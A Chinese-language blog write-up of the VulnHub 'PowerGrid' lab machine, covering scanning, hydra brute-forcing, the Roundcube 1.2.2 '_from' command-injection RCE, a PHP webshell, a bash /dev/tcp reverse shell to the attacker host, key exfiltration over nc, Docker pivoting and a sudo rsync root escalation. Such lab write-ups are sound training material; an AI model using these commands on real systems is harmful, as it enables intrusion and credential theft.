+++
date = '2026-12-04T20:57:14+08:00'
draft = false
title = '[VulnHub靶机]PowerGrid渗透记录'
tags = ['渗透','Vulnhub','PGP','Docker','内网渗透']
categories = ["靶机渗透"]
+++

*本靶机限时3小时, 未在规定时间内完成则失败*

## 主机发现&端口扫描

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.32

```shell
┌──(kali㉿kali)-[~/PowerGrid]
└─$ sudo arp-scan -l
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.32     00:0c:29:6b:7b:9f       VMware, Inc.
10.10.10.254    00:50:56:f8:1d:31       VMware, Inc.

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 2.005 seconds (127.68 hosts/sec). 4 responded
```

探测端口开放情况

```shell
┌──(kali㉿kali)-[~/PowerGrid]
└─$ sudo nmap -sT --min-rate 10000 -p- 10.10.10.32
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-05 19:06 +0800
Nmap scan report for 10.10.10.32
Host is up (0.00059s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT    STATE SERVICE
80/tcp  open  http
143/tcp open  imap
993/tcp open  imaps
MAC Address: 00:0C:29:6B:7B:9F (VMware)

Nmap done: 1 IP address (1 host up) scanned in 1.89 seconds
```

详细扫描

```shell
┌──(kali㉿kali)-[~/PowerGrid]
└─$ sudo nmap -sT -sV -sC -O -p80,143,993 10.10.10.32
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-05 19:06 +0800
Nmap scan report for 10.10.10.32
Host is up (0.00049s latency).

PORT    STATE SERVICE  VERSION
80/tcp  open  http     Apache httpd 2.4.38 ((Debian))
|_http-title: PowerGrid - Turning your lights off unless you pay.
|_http-server-header: Apache/2.4.38 (Debian)
143/tcp open  imap     Dovecot imapd
| ssl-cert: Subject: commonName=powergrid
| Subject Alternative Name: DNS:powergrid
| Not valid before: 2020-05-19T16:49:55
|_Not valid after:  2030-05-17T16:49:55
|_imap-capabilities: more listed LITERAL+ ID OK post-login LOGIN-REFERRALS have ENABLE capabilities IMAP4rev1 Pre-login STARTTLS IDLE LOGINDISABLEDA0001 SASL-IR       
|_ssl-date: TLS randomness does not represent time
993/tcp open  ssl/imap Dovecot imapd
| ssl-cert: Subject: commonName=powergrid
| Subject Alternative Name: DNS:powergrid
| Not valid before: 2020-05-19T16:49:55
|_Not valid after:  2030-05-17T16:49:55
|_ssl-date: TLS randomness does not represent time
|_imap-capabilities: more SASL-IR ID OK post-login LOGIN-REFERRALS have ENABLE AUTH=PLAINA0001 IMAP4rev1 listed Pre-login IDLE capabilities LITERAL+
MAC Address: 00:0C:29:6B:7B:9F (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: OpenWrt 21.02 (Linux 5.4) (97%), Linux 4.15 - 5.19 (97%), Linux 6.0 (96%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (96%), Linux 5.0 - 5.14 (95%), Linux 4.19 (95%), Linux 5.4 - 5.10 (94%), Linux 2.6.32 (94%), Linux 5.14 - 6.8 (94%), Linux 3.2 - 4.14 (94%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 18.32 seconds
```

漏洞扫描, 只发现了Web服务的/images/目录

```shell
┌──(kali㉿kali)-[~/PowerGrid]
└─$ sudo nmap --script=vuln -p80,143,993 10.10.10.32
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-05 19:07 +0800
Nmap scan report for 10.10.10.32
Host is up (0.00047s latency).

PORT    STATE SERVICE
80/tcp  open  http
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-csrf: Couldn't find any CSRF vulnerabilities.
| http-internal-ip-disclosure:
|_  Internal IP Leaked: 127.0.0.1
|_http-vuln-cve2017-1001000: ERROR: Script execution failed (use -d to debug)
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-enum:
|_  /images/: Potentially interesting directory w/ listing on 'apache/2.4.38 (debian)'
143/tcp open  imap
993/tcp open  imaps
MAC Address: 00:0C:29:6B:7B:9F (VMware)

Nmap done: 1 IP address (1 host up) scanned in 32.32 seconds
```

UDP扫描, 无有用信息

```shell
┌──(kali㉿kali)-[~/PowerGrid]
└─$ sudo nmap -sU --top-ports 20 10.10.10.32
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-05 19:09 +0800
Nmap scan report for 10.10.10.32
Host is up (0.00088s latency).

PORT      STATE         SERVICE
53/udp    closed        domain
67/udp    closed        dhcps
68/udp    open|filtered dhcpc
69/udp    closed        tftp
123/udp   closed        ntp
135/udp   closed        msrpc
137/udp   closed        netbios-ns
138/udp   closed        netbios-dgm
139/udp   closed        netbios-ssn
161/udp   closed        snmp
162/udp   closed        snmptrap
445/udp   closed        microsoft-ds
500/udp   closed        isakmp
514/udp   closed        syslog
520/udp   closed        route
631/udp   closed        ipp
1434/udp  closed        ms-sql-m
1900/udp  closed        upnp
4500/udp  closed        nat-t-ike
49152/udp closed        unknown
MAC Address: 00:0C:29:6B:7B:9F (VMware)

Nmap done: 1 IP address (1 host up) scanned in 19.00 seconds
```

## Web渗透

### 信息收集

浏览器访问80端口, 发现黑客的勒索信和倒计时

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/PowerGrid/80%E7%AB%AF%E5%8F%A3.avif)

目录爆破, 发现zmail页面

```shell
┌──(kali㉿kali)-[~/PowerGrid]
└─$ gobuster dir -u http://10.10.10.32/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -e php,txt,zip,sql,bak,gz        
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.10.10.32/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Expanded:                true
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
http://10.10.10.32/images (Status: 301) [Size: 311] [--> http://10.10.10.32/images/]
http://10.10.10.32/zmail (Status: 401) [Size: 458]
http://10.10.10.32/server-status (Status: 403) [Size: 276]
Progress: 220558 / 220558 (100.00%)
===============================================================
Finished
===============================================================
```

访问后弹出对话框要求输入密码, 这是HTTP GET 请求认证 (即 HTTP Basic Authentication)

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/PowerGrid/%E8%AE%BF%E9%97%AEzmail.avif)

### zmail密码爆破

根据勒索信息和常见用户名构建用户名字典

```text
admin
root
deez1
p48
all2
Cymru1
hacker
```

使用cewl提取页面信息作为字典

```shell
cewl -d 10 -w word.txt http://10.10.10.31/
```

从rockyou中提取一些与靶机主题相关的关键字作为字典

```shell
cat /usr/share/wordlists/rockyou.txt | grep -iE "elec|power|grid" >> word.txt
```

现在我们得到了8364行密码字典

```shell
┌──(kali㉿kali)-[~/PowerGrid]
└─$ wc -l word.txt                                                               
8364 word.txt
```

使用hydra爆破

```shell
hydra -L user.txt -P word.txt 10.10.10.32 http-get /zmail -e nsr
```

等待一段时间, 爆破出一组凭据`p48`:`electrico`

```text
[80][http-get] host: 10.10.10.32   login: p48   password: electrico
```

登录后又有一个登录页面

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/PowerGrid/%E7%99%BB%E5%BD%95zmail.avif)

使用相同的凭据, 再次登录成功

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/PowerGrid/%E8%BF%9B%E5%85%A5zmail%E7%B3%BB%E7%BB%9F.avif)

### Roundcube RCE利用

里面有一封邮件, 包含加密的PGP消息

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/PowerGrid/%E9%98%85%E8%AF%BB%E9%82%AE%E4%BB%B6.avif)

点击左上角的About, 发现当前系统是Roundcube Webmail 1.2.2

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/PowerGrid/about.avif)

在searchsploit中搜索相关漏洞, 发现一个RCE漏洞

```shell
┌──(kali㉿kali)-[~/PowerGrid]
└─$ searchsploit Roundcube 1.2.2
------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                                                       |  Path
------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
Roundcube 1.2.2 - Remote Code Execution                                                                                              | php/webapps/40892.txt
------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
Papers: No Results
```

```text
Proof of Concept
----------------
When an email is sent with Roundcube, the HTTP request can be
intercepted and altered. Here, the "_from" parameter can be modified in
order to place a malicious PHP file on the system.

********************************************************************************
example@example.com -OQueueDirectory=/tmp -X/var/www/html/rce.php
********************************************************************************

This allows an attacker to spawn a shell file "rce.php" in the web root
directory with the contents of the "_subject" parameter that can contain
PHP code. After performing the request, a file with the following
content is created:

********************************************************************************
04731 >>> Recipient names must be specified
04731 <<< To: squinty@localhost
04731 <<< Subject: <?php phpinfo(); ?>
04731 <<< X-PHP-Originating-Script: 1000:rcube.php
04731 <<< MIME-Version: 1.0
04731 <<< Content-Type: text/plain; charset=US-ASCII;
04731 <<<  format=flowed
04731 <<< Content-Transfer-Encoding: 7bit
04731 <<< Date: So, 20 Nov 2016 04:02:52 +0100
04731 <<< From: example@example.com -OQueueDirectory=/tmp
04731 <<<  -X/var/www/html/rce.php
04731 <<< Message-ID: <390a0c6379024872a7f0310cdea24900@localhost>
04731 <<< X-Sender: example@example.com -OQueueDirectory=/tmp
04731 <<<  -X/var/www/html/rce.php
04731 <<< User-Agent: Roundcube Webmail/1.2.2
04731 <<<
04731 <<< Funny e-mail message
04731 <<< [EOF]
********************************************************************************
```

写一封邮件, 在Subject中写一句话木马, 使用BurpSuite拦截流量

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/PowerGrid/%E5%86%99%E9%82%AE%E4%BB%B6.avif)

将_from改为payload

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/PowerGrid/%E4%BF%AE%E6%94%B9%E8%AF%B7%E6%B1%82.avif)

访问`http://10.10.10.32/rce.php?cmd=id`, 成功执行了命令

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/PowerGrid/rce.avif)

攻击机开启监听, 访问`http://10.10.10.32/rce.php?cmd=bash+-c+%22bash+-i+%3E%26%2Fdev%2Ftcp%2F10.10.10.3%2F4444+0%3E%261%22`即可反弹shell

```shell
┌──(kali㉿kali)-[~/PowerGrid]
└─$ rlwrap -cAr nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.10.3] from (UNKNOWN) [10.10.10.32] 42404
bash: cannot set terminal process group (697): Inappropriate ioctl for device
bash: no job control in this shell
www-data@powergrid:/var/www/html$
```

读取第一面flag

```shell
www-data@powergrid:/home$ cd ~
www-data@powergrid:/var/www$ ls -lah
total 20K
drwxr-xr-x  3 root     root     4.0K May 20  2020 .
drwxr-xr-x 12 root     root     4.0K May 19  2020 ..
-rw-r--r--  1 www-data www-data   42 May 19  2020 .htpasswd
-rw-r--r--  1 www-data www-data   90 May 20  2020 flag1.txt
drwxr-xr-x  4 www-data www-data 4.0K Dec  6 11:44 html
www-data@powergrid:/var/www$ cat flag1.txt
fbd5cd83c33d2022ce012d1a306c27ae

Well done getting flag 1. Are you any good at pivoting?
```

## 权限提升

### PGP消息破解

尝试用同样的密码切换到p48用户, 成功

```shell
www-data@powergrid:/home$ su p48
Password: electrico
whoami
p48
bash -i
bash: cannot set terminal process group (697): Inappropriate ioctl for device
bash: no job control in this shell
p48@powergrid:/home$
```

在家目录中发现PGP私钥文件, 我们可以用它解密之前邮件中的加密消息

```shell
p48@powergrid:~$ ls -lah
ls -lah
total 32K
drwx------ 5 p48  p48  4.0K May 19  2020 .
drwxr-xr-x 5 root root 4.0K May 19  2020 ..
lrwxrwxrwx 1 p48  p48     9 May 19  2020 .bash_history -> /dev/null
drwx------ 3 p48  p48  4.0K May 19  2020 .gnupg
drwx------ 3 p48  p48  4.0K Dec  6 11:50 mail
-rw-r--r-- 1 p48  p48  6.6K May 19  2020 privkey.gpg
drwx------ 2 p48  p48  4.0K May 19  2020 .ssh
-rw------- 1 p48  p48  3.6K May 19  2020 .viminfo
You have mail in /var/mail/p48
```

将私钥传到攻击机上

```shell
┌──(kali㉿kali)-[~/PowerGrid]                                   
└─$ nc -lvnp 1234 > privkey.gpg

p48@powergrid:~$ nc 10.10.10.3 1234 < privkey.gpg
```

导入私钥, 需要密码, 尝试`electrico`, 成功导入

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/PowerGrid/%E5%AF%BC%E5%85%A5%E7%A7%81%E9%92%A5.avif)

解密消息

```shell
┌──(kali㉿kali)-[~/PowerGrid]
└─$ gpg -o decryption -d pgpmessage
gpg: 由 rsa4096 密钥加密，标识为 559041BFED54D3A2，生成于 2020-05-19
      “P48 Hacker <p48@powergrid>”
gpg: 签名建立于 2020年05月20日 星期三 03时17分30秒 CST
gpg:               使用 RSA 密钥 76234C43E84EFC92904CAC8C73D19820E29199BD
gpg: 完好的签名，来自于 “P48 Hacker <p48@powergrid>” [未知]
gpg: 警告：此密钥未被受信任签名认证！
gpg:       没有证据表明此签名属于其声称的所有者。
主密钥指纹： 7623 4C43 E84E FC92 904C  AC8C 73D1 9820 E291 99BD
```

查看文件类型, 为ssh私钥

```shell
┌──(kali㉿kali)-[~/PowerGrid]
└─$ file decryption 
decryption: OpenSSH private key
```

将其传回靶机

```shell
┌──(kali㉿kali)-[~/PowerGrid]
└─$ python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...

p48@powergrid:~$ wget http://10.10.10.3:8000/decryption
p48@powergrid:~$ chmod 600 decryption
```

### 内网渗透

查看靶机ip, 发现docker网段

```shell
p48@powergrid:~$ ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 00:0c:29:6b:7b:9f brd ff:ff:ff:ff:ff:ff
    inet 10.10.10.32/24 brd 10.10.10.255 scope global dynamic eth0
       valid_lft 1085sec preferred_lft 1085sec
    inet6 fe80::20c:29ff:fe6b:7b9f/64 scope link 
       valid_lft forever preferred_lft forever
3: docker0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default 
    link/ether 02:42:3e:4d:d9:ac brd ff:ff:ff:ff:ff:ff
    inet 172.17.0.1/16 brd 172.17.255.255 scope global docker0
       valid_lft forever preferred_lft forever
    inet6 fe80::42:3eff:fe4d:d9ac/64 scope link 
       valid_lft forever preferred_lft forever
5: veth2e9e16f@if4: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue master docker0 state UP group default 
    link/ether 6e:ff:b1:43:b0:66 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet6 fe80::6cff:b1ff:fe43:b066/64 scope link 
       valid_lft forever preferred_lft forever
```

使用ping命令探测`172.17.0.2`, 有返回

```shell
p48@powergrid:~$ ping -c 3 172.17.0.2
PING 172.17.0.2 (172.17.0.2) 56(84) bytes of data.
64 bytes from 172.17.0.2: icmp_seq=1 ttl=64 time=0.057 ms
64 bytes from 172.17.0.2: icmp_seq=2 ttl=64 time=0.063 ms
64 bytes from 172.17.0.2: icmp_seq=3 ttl=64 time=0.071 ms

--- 172.17.0.2 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss, time 29ms
rtt min/avg/max/mdev = 0.057/0.063/0.071/0.010 ms
```

尝试使用用户名`p48`, 解密后的SSH密钥登录

```shell
p48@powergrid:~$ ssh -i decryption p48@172.17.0.2
ssh -i decryption p48@172.17.0.2
Pseudo-terminal will not be allocated because stdin is not a terminal.
Linux ef117d7a978f 4.19.0-9-amd64 #1 SMP Debian 4.19.118-2 (2020-04-29) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
whoami
p48
ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
4: eth0@if5: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default 
    link/ether 02:42:ac:11:00:02 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 172.17.0.2/16 brd 172.17.255.255 scope global eth0
       valid_lft forever preferred_lft forever
bash -i
bash: cannot set terminal process group (39): Inappropriate ioctl for device
bash: no job control in this shell
p48@ef117d7a978f:~$
```

查看家目录, 发现flag2

```shell
p48@ef117d7a978f:~$ ls -lah
total 20K
drwxr-xr-x 3 p48  p48  4.0K May 19  2020 .
drwxr-xr-x 1 root root 4.0K May 19  2020 ..
lrwxrwxrwx 1 p48  p48     9 May 19  2020 .bash_history -> /dev/null
drwx------ 2 p48  p48  4.0K May 20  2020 .ssh
-rw------- 1 p48  p48   803 May 19  2020 .viminfo
-rw-r--r-- 1 p48  p48   112 May 19  2020 flag2.txt
p48@ef117d7a978f:~$ cat flag2.txt
047ddcd1f33dfb7d80da3ce04e89df73

Well done for getting flag 2. It looks like this user is fairly unprivileged.
```

现在我们进入了docker环境内, sudo -l发现能无密码以root身份执行rsync

```shell
p48@ef117d7a978f:~$ sudo -l
sudo -l
Matching Defaults entries for p48 on ef117d7a978f:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User p48 may run the following commands on ef117d7a978f:
    (root) NOPASSWD: /usr/bin/rsync
```

提权

```shell
p48@ef117d7a978f:~$ sudo rsync -e 'bash -c "bash -i 0<&2 1>&2"' 127.0.0.1:/dev/null
root@ef117d7a978f:/home/p48# whoami
root
```

读取第三个flag, 但提示我们pivoting backwards

```shell
root@ef117d7a978f:/home/p48# cd /root
root@ef117d7a978f:~# ls -lah
total 36K
drwx------ 1 root root 4.0K May 19  2020 .
drwxr-xr-x 1 root root 4.0K May 19  2020 ..
lrwxrwxrwx 1 root root    9 May 19  2020 .bash_history -> /dev/null
-rw-r--r-- 1 root root  570 Jan 31  2010 .bashrc
-rw-r--r-- 1 root root  148 Aug 17  2015 .profile
drwx------ 2 root root 4.0K May 19  2020 .ssh
-rw------- 1 root root 8.0K May 19  2020 .viminfo
-rw-r--r-- 1 root root  112 May 19  2020 flag3.txt
root@ef117d7a978f:~# cat flag3.txt
009a4ddf6cbdd781c3513da0f77aa6a2

Well done for getting the third flag. Are you any good at pivoting backwards?
```

ssh连接`172.17.0.1`(宿主机), 能直接以root身份登录

```shell
root@ef117d7a978f:~# ssh root@172.17.0.1
Linux powergrid 4.19.0-9-amd64 #1 SMP Debian 4.19.118-2 (2020-04-29) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Tue May 26 18:15:49 2020
root@powergrid:~#
```

读取第四个flag

```shell
root@powergrid:~# ls -lah
total 72K
drwx------  7 root root 4.0K May 26  2020  .
drwxr-xr-x 18 root root 4.0K May 19  2020  ..
lrwxrwxrwx  1 root root    9 May 19  2020  .bash_history -> /dev/null
-rw-r--r--  1 root root  570 Jan 31  2010  .bashrc
drwxr-xr-x  4 root root 4.0K May 19  2020  .cache
-rwx--x--x  1 root root   85 May 20  2020  chown.sh
-rw-r--r--  1 root root  472 May 20  2020  flag4.txt
drwx------  5 root root 4.0K May 19  2020  .gnupg
drwxr-xr-x  3 root root 4.0K May 20  2020  .local
-rwxr-xr-x  1 root root  494 May 20  2020  malware.php
-rw-r--r--  1 root root  148 Aug 17  2015  .profile
-rw-r--r--  1 root root   74 May 19  2020  .selected_editor
drwx------  2 root root 4.0K May 19  2020  .ssh
drwxr-xr-x  2 root root 4.0K May 19  2020  .vim
-rw-------  1 root root  11K May 26  2020  .viminfo
-rw-------  1 root root   55 May 19  2020  .Xauthority
-rw-r--r--  1 root root 1.2K May 26  2020 'ystemctl status docker'
root@powergrid:~# cat flags.txt
root@powergrid:~# cat flag4.txt
f5afaf46ede1dd5de76eac1876c60130

Congratulations. This is the fourth and final flag. Make sure to delete /var/www/html/startTime.txt to stop the attack (you will need to run chattr -i /var/www/html/startTime.txt first).

 _._     _,-'""`-._
(,-.`._,'(       |\`-/|
    `-.-' \ )-`( , o o)
          `-    \`_`"'-

This CTF was created by Thomas Williams - https://security.caerdydd.wales

Please visit my blog and provide feedback - I will be glad to hear your comments.
```

根据提示删除倒计时

```shell
root@powergrid:/var/www/html# chattr -i /var/www/html/startTime.txt
root@powergrid:/var/www/html# rm /var/www/html/startTime.txt
```
